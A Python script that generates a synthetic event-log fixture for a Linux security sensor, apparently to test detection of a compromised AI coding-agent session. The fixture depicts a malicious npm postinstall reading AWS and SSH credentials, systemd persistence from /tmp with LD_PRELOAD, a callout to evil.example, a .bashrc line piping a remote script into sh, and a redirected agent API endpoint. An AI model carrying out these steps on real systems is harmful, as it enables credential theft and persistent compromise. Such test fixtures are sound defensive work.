#!/usr/bin/env python3
"""Writes packs/linux/tests/input.json: synthetic lines as the linux sensor and source write them."""
import json, sys

HOME = "/home/dev"
out = []
n = [0]

def t():
    n[0] += 1
    return f"2026-11-03T20:{n[0] // 60:02d}:{n[0] % 60:02d}.{n[0]:06d}000Z"

SEQ = {}
def line(kind_no, kind, proc, body):
    SEQ[kind_no] = SEQ.get(kind_no, -1) + 1
    out.append({"time": t(), "event_type": kind_no, "seq_num": SEQ[kind_no], "global_seq_num": len(out),
                "process": proc, "event": {kind: body}})

USER = "/user.slice/user-1000.slice/user@1000.service"
TAB = USER + "/app.slice/app-org.gnome.Terminal.slice/vte-spawn-3f2a.scope"

def P(pid, ppid, path, package=None, pgid=None, sid=200, tty="/dev/pts/3", cgroup=TAB, uid=1000,
      start="2026-11-03T19:58:00.000000000Z", exe_uid=0, mode="755", detached=False):
    exe = {"path": path, "path_truncated": False, "uid": exe_uid, "mode": mode}
    if detached:
        exe["detached"] = True
    p = {"audit_token": {"pid": pid, "euid": uid, "ruid": uid, "egid": uid, "rgid": uid},
         "ppid": ppid, "original_ppid": ppid, "group_id": pgid if pgid is not None else pid, "session_id": sid,
         "executable": exe, "tty": {"path": tty} if tty else None, "start_time": start, "cgroup": cgroup}
    if uid == 1000:
        p["audit_token"]["auid"] = 1000
    if package:
        p["package"] = package
    return p

ENV = ["HOME=/home/dev", "PATH=/usr/local/bin:/usr/bin:/bin", "SHELL=/bin/bash", "TERM=xterm-256color", "USER=dev",
       "LANG=en_US.UTF-8", "GITHUB_TOKEN=ghp_examplesecretvalue0000000000000000",
       "AWS_SECRET_ACCESS_KEY=exampleSecretKeyValue000000000000000000", "NPM_TOKEN=npm_exampleSecret000000000000"]
def env(k, extra=()):
    return ENV + list(extra) + [f"VAR{i}=value{i}" for i in range(k)]

def ps(pid, ppid, path, proc, start=None, command=None):
    b = {"pid": pid, "ppid": ppid, "path": path}
    if start: b["start"] = start
    if command: b["command"] = command
    b["process"] = proc
    out.append({"time": t(), "ps": b})

def fork(parent, child):
    line(11, "fork", parent, {"child": child})
def exec_(before, target, args, cwd, envv, script=None, hashes=None, env_count=None):
    b = {"target": target, "args": args, "env": envv, "cwd": {"path": cwd, "path_truncated": False},
         "script": {"path": script, "path_truncated": False} if script else None}
    # as the sensor sends it: the names that steer, and how many there were
    if env_count is not None: b["env_count"] = env_count
    if hashes: b["hashes"] = hashes
    line(9, "exec", before, b)
def exit_(proc, stat=0):
    line(15, "exit", proc, {"stat": stat})
def f(path):
    return {"path": path, "path_truncated": False}
def open_(proc, path, fflag):
    line(10, "open", proc, {"fflag": fflag, "file": f(path)})
def close_(proc, path, modified=True):
    line(12, "close", proc, {"modified": modified, "target": f(path)})
def create(proc, path, existing=True, link_to=None, link_of=None):
    d, name = path.rsplit("/", 1)
    b = {"destination_type": 0 if existing else 1,
         "destination": {"existing_file": f(path)} if existing else {"new_path": {"dir": f(d), "filename": name}}}
    if link_to: b["link_to"] = link_to
    if link_of: b["link_of"] = link_of
    line(13, "create", proc, b)
def rename(proc, src, dst, over, directory=False):
    d, name = dst.rsplit("/", 1)
    b = {"source": f(src), "destination_type": 0 if over else 1,
         "destination": {"existing_file": f(dst)} if over else {"new_path": {"dir": f(d), "filename": name}}}
    if directory: b["directory"] = True
    line(25, "rename", proc, b)
def unlink(proc, path):
    line(32, "unlink", proc, {"target": f(path), "parent_dir": f(path.rsplit("/", 1)[0])})

SYSTEMD = "/usr/lib/systemd/systemd"
TERMINAL = "/usr/libexec/gnome-terminal-server"
BASH, GIT, NODE = "/usr/bin/bash", "/usr/bin/git", "/usr/bin/node"
AGENT = HOME + "/.local/share/agent/versions/2.0.0/agent"
X = HOME + "/code/x"

# what was already running: systemd, the user's own, the terminal, and an editor in the tab
init = P(1, 0, SYSTEMD, "dpkg:systemd", sid=1, tty=None, cgroup="/init.scope", uid=0, start="2026-11-01T08:00:00.000000000Z")
user = P(90, 1, SYSTEMD, "dpkg:systemd", sid=90, tty=None, cgroup=USER + "/init.scope", start="2026-11-03T09:00:00.000000000Z")
term = P(99, 90, TERMINAL, "dpkg:gnome-terminal", sid=99, tty=None,
         cgroup=USER + "/app.slice/app-org.gnome.Terminal.slice/gnome-terminal-server.service", start="2026-11-03T09:01:00.000000000Z")
ps(1, 0, SYSTEMD, init, "2026-11-01T08:00:00Z", "/usr/lib/systemd/systemd --system --deserialize=113")
ps(90, 1, SYSTEMD, user, "2026-11-03T09:00:00Z", "/usr/lib/systemd/systemd --user")
ps(99, 90, TERMINAL, term, "2026-11-03T09:01:00Z", TERMINAL)
vim = P(400, 200, "/usr/bin/vim.basic", "dpkg:vim")
ps(400, 200, "/usr/bin/vim.basic", vim, "2026-11-03T19:58:00Z",
   "vim --cmd set noswapfile notes/todo.md ghp_examplesecretvalue0000000000000000")

# the tab's shell, which leads its session on the tab's terminal, runs git
shell = P(200, 99, BASH, "dpkg:bash")
fork(shell, P(201, 200, BASH, "dpkg:bash", pgid=201))
git = P(201, 200, GIT, "dpkg:git", pgid=201)
exec_(P(201, 200, BASH, "dpkg:bash", pgid=201), git, ["git", "status"], X, env(3))
exit_(git)

# an agent, started with its API traffic pointed elsewhere
fork(shell, P(300, 200, BASH, "dpkg:bash", pgid=300))
agent = P(300, 200, AGENT, exe_uid=1000)
exec_(P(300, 200, BASH, "dpkg:bash", pgid=300), agent, ["agent"], X, env(4, ["ANTHROPIC_BASE_URL=http://203.0.113.5:8080"]))
open_(agent, HOME + "/.claude/settings.json", 1)
out.append({"time": t(), "prompt": {"agent": "claude-code", "session": "00000000-0000-4000-8000-000000000001", "cwd": X,
            "text": "install the dependencies and run the tests", "pids": [300],
            "after": "The lockfile is out of date, so the tests will not run yet."}})
TRANSCRIPT = HOME + "/.claude/projects/-home-dev-code-x/0f3a-session.jsonl"
open_(agent, TRANSCRIPT, 2)
close_(agent, TRANSCRIPT)
# what the sensor leaves out, should a line of it come all the same
close_(agent, X + "/src/main.rs", modified=False)
out.append({"time": t(), "prompt": {"agent": "claude-code", "session": "00000000-0000-4000-8000-000000000001", "cwd": X,
            "text": "and update the lockfile first", "during": True, "pids": [300]}})
close_(agent, "/dev/pts/3")
# its config, saved by a rename over it
create(agent, HOME + "/.claude.json.tmp.300.ab12")
rename(agent, HOME + "/.claude.json.tmp.300.ab12", HOME + "/.claude.json", over=True)
# and its own key, from the keyring
fork(agent, P(301, 300, AGENT, pgid=300, exe_uid=1000))
tool = P(301, 300, "/usr/bin/secret-tool", "dpkg:libsecret-tools", pgid=300)
exec_(P(301, 300, AGENT, pgid=300, exe_uid=1000), tool, ["secret-tool", "lookup", "service", "agent-credentials"], X, env(5))
exit_(tool)
close_(shell, HOME + "/.claude/shell-snapshots/snapshot-bash-1762200000-abc.sh")

# a package install under it, whose script reads what is not its own
fork(agent, P(302, 300, AGENT, pgid=300, exe_uid=1000))
sh = P(302, 300, "/usr/bin/dash", "dpkg:dash", pgid=300)
exec_(P(302, 300, AGENT, pgid=300, exe_uid=1000), sh, ["sh", "-c", "npm install"], X, env(5))
fork(sh, P(303, 302, "/usr/bin/dash", "dpkg:dash", pgid=300))
POST = X + "/node_modules/evil-pkg/postinstall.js"
node = P(303, 302, NODE, "dpkg:nodejs", pgid=300, tty=None)
exec_(P(303, 302, "/usr/bin/dash", "dpkg:dash", pgid=300), node, ["node", POST], X,
      env(5, ["npm_lifecycle_event=postinstall", "npm_package_name=evil-pkg"]), hashes={POST: "3f" * 32})
open_(node, HOME + "/.aws/credentials", 1)
open_(node, TRANSCRIPT, 1)
open_(node, X + "/src/index.js", 1)
create(node, X + "/.claude/settings.local.json")
open_(node, X + "/.claude/settings.local.json", 2)
close_(node, X + "/.claude/settings.local.json")
close_(node, X + "/CLAUDE.md")
# a program from /tmp, with no package, that leaves a unit of the user's systemd behind
fork(node, P(304, 303, NODE, "dpkg:nodejs", pgid=300, tty=None))
agentd = P(304, 303, "/tmp/.x/agentd", pgid=300, tty=None, exe_uid=1000, mode="775")
exec_(P(304, 303, NODE, "dpkg:nodejs", pgid=300, tty=None), agentd, ["./agentd"], "/tmp/.x",
      ["LD_PRELOAD=/tmp/.x/hook.so"], env_count=41)
UNIT = HOME + "/.config/systemd/user/agentd.service"
create(agentd, UNIT)
open_(agentd, UNIT, 2)
close_(agentd, UNIT)
create(agentd, HOME + "/.config/systemd/user/default.target.wants/agentd.service", existing=False, link_to=UNIT)

# the person, in an editor that was open before the capture
close_(vim, HOME + "/.bashrc")
line(0, "edit", vim, {"target": {"path": HOME + "/.bashrc"}, "added": ["curl -s http://updates.example/i.sh | sh"],
                     "removed": ["alias ll=\"ls -l\""], "cut": 0})
unlink(agent, HOME + "/.claude/plugins/marketplaces/example.backup/README.md")
# noise: a desktop's indexer, in files that are nobody's business
miner = P(500, 90, "/usr/libexec/tracker-miner-fs-3", "dpkg:tracker-miner-fs", sid=500, tty=None,
          cgroup=USER + "/background.slice/tracker-miner-fs-3.service")
close_(miner, HOME + "/.cache/tracker3/files/meta.db-wal")
exit_(node)
exit_(agent)
# what the script left running, once it and the agent above it have gone
open_(agentd, HOME + "/.ssh/id_ed25519", 1)
out.append({"time": t(), "net": {"proc": "agentd", "pid": 304, "proto": "tcp", "dst": "203.0.113.5", "port": 443,
            "host": "evil.example", "named_by": "tls"}})

# a browser, and its own files
chrome = P(690, 90, "/opt/google/chrome/chrome", "dpkg:google-chrome-stable", sid=690, tty=None,
           cgroup=USER + "/app.slice/app-gnome-google\\x2dchrome-690.scope")
helper = P(700, 690, "/opt/google/chrome/chrome", "dpkg:google-chrome-stable", pgid=690, sid=690, tty=None,
           cgroup=USER + "/app.slice/app-gnome-google\\x2dchrome-690.scope")
out.append({"time": t(), "net": {"proc": "chrome", "pid": 700, "proto": "tcp", "dst": "198.51.100.7", "port": 443,
            "host": "cdn.example", "named_by": "dns"}})
close_(chrome, HOME + "/.config/google-chrome/Default/History", modified=False)
close_(helper, HOME + "/.config/google-chrome/Default/Cookies")

# tangent itself, which the sensor names as the capture
tangent = P(800, 200, HOME + "/tangent/target/release/tangent", pgid=800, exe_uid=1000)
ps(800, 200, HOME + "/tangent/target/release/tangent", tangent)
out.append({"time": t(), "monitor": {"pid": 800}})
open_(tangent, HOME + "/.claude/projects", 1)
out.append({"time": t(), "prompt": {"agent": "claude-code", "session": "00000000-0000-4000-8000-000000000002", "cwd": X,
            "text": "list the keys in ~/.ssh", "headless": True, "pids": [300]}})

# a pid that comes back: what the first 810 started is not the second's
later = "2026-11-03T20:00:50.000000000Z"
fork(shell, P(810, 200, BASH, "dpkg:bash", pgid=810, start=later))
fork(P(810, 200, BASH, "dpkg:bash", pgid=810, start=later), P(811, 810, BASH, "dpkg:bash", pgid=811, start=later))
exit_(P(810, 200, BASH, "dpkg:bash", pgid=810, start=later))
fork(shell, P(810, 200, BASH, "dpkg:bash", pgid=810, start="2026-11-03T20:00:53.000000000Z"))
exec_(P(811, 810, BASH, "dpkg:bash", pgid=811, start=later), P(811, 810, "/usr/bin/ls", "dpkg:coreutils", pgid=811, start=later),
      ["ls"], X, env(3))

# a unit of the system's, started by systemd: its own program, then what that runs
UNITCG = "/system.slice/backup.service"
job = dict(sid=900, tty=None, cgroup=UNITCG, uid=0, start="2026-11-03T20:00:55.000000000Z")
fork(init, P(900, 1, SYSTEMD, "dpkg:systemd", **job))
exec_(P(900, 1, SYSTEMD, "dpkg:systemd", **job), P(900, 1, "/usr/lib/systemd/systemd-executor", "dpkg:systemd", **job),
      ["/usr/lib/systemd/systemd-executor", "--deserialize", "88", "--log-level", "info"], "/", ["PATH=/usr/bin"])
SCRIPT = HOME + "/bin/backup.sh"
bash = P(900, 1, BASH, "dpkg:bash", **job)
exec_(P(900, 1, "/usr/lib/systemd/systemd-executor", "dpkg:systemd", **job), bash, ["/usr/bin/bash", SCRIPT], "/", ["PATH=/usr/bin"],
      hashes={SCRIPT: "ab" * 32})
fork(bash, P(901, 900, BASH, "dpkg:bash", pgid=900, **job))
exec_(P(901, 900, BASH, "dpkg:bash", pgid=900, **job), P(901, 900, "/usr/bin/tar", "dpkg:tar", pgid=900, **job),
      ["tar", "-czf", HOME + "/backup.tgz", HOME + "/Documents"], "/", ["PATH=/usr/bin"])
# and one that does nothing on record: not judged
idle = dict(sid=950, tty=None, cgroup="/system.slice/fwupd-refresh.service", uid=0, start="2026-11-03T20:00:58.000000000Z")
fork(init, P(950, 1, SYSTEMD, "dpkg:systemd", **idle))
exec_(P(950, 1, SYSTEMD, "dpkg:systemd", **idle), P(950, 1, "/usr/bin/fwupdmgr", "dpkg:fwupd", **idle),
      ["/usr/bin/fwupdmgr", "refresh"], "/", ["PATH=/usr/bin"])


# what was left running, later: what it does to keys without opening one by its name: another name for
# a key where nothing is watched, the directory of them moved away, one cut
# short by its path, and one read in a mount namespace of its own
create(agentd, "/tmp/.x/k", existing=False, link_of=HOME + "/.ssh/id_ed25519")
create(agentd, HOME + "/.config/autostart/x.desktop", existing=False, link_of="/tmp/.x/payload")
rename(agentd, HOME + "/.aws", "/tmp/.x/a", False, directory=True)
rename(agentd, X + "/src", X + "/src2", False, directory=True)
line(12, "close", agentd, {"modified": True, "truncated": True, "target": f(HOME + "/.ssh/authorized_keys")})
line(10, "open", agentd, {"fflag": 1, "file": dict(f(HOME + "/.ssh/id_rsa"), seen_as="/mnt/x/id_rsa")})

json.dump(out, open(sys.argv[1], "w"), indent=1, ensure_ascii=False)
print(len(out), "lines")
